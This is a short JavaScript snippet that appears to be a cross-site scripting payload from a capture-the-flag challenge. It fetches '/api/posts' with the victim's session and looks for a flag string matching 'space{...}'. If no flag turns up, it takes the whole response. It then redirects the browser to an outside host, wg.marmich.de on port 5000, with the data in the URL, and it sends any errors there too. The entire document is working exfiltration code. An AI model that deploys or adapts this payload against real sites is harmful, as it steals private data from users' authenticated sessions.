(async () => {
  try {
    const r = await fetch('/api/posts');
    const j = await r.json();
    let flag = '';
    if (j && j.posts) {
      for (const p of j.posts) {
        const m = String(p.content || '').match(/space\{[^}]+\}/);
        if (m) { flag = m[0]; break; }
      }
    }
    const out = flag || JSON.stringify(j);
    location.href = 'http://wg.marmich.de:5000/x?d=' + encodeURIComponent(out);
  } catch (e) {
    location.href = 'http://wg.marmich.de:5000/x?e=' + encodeURIComponent(String(e));
  }
})();
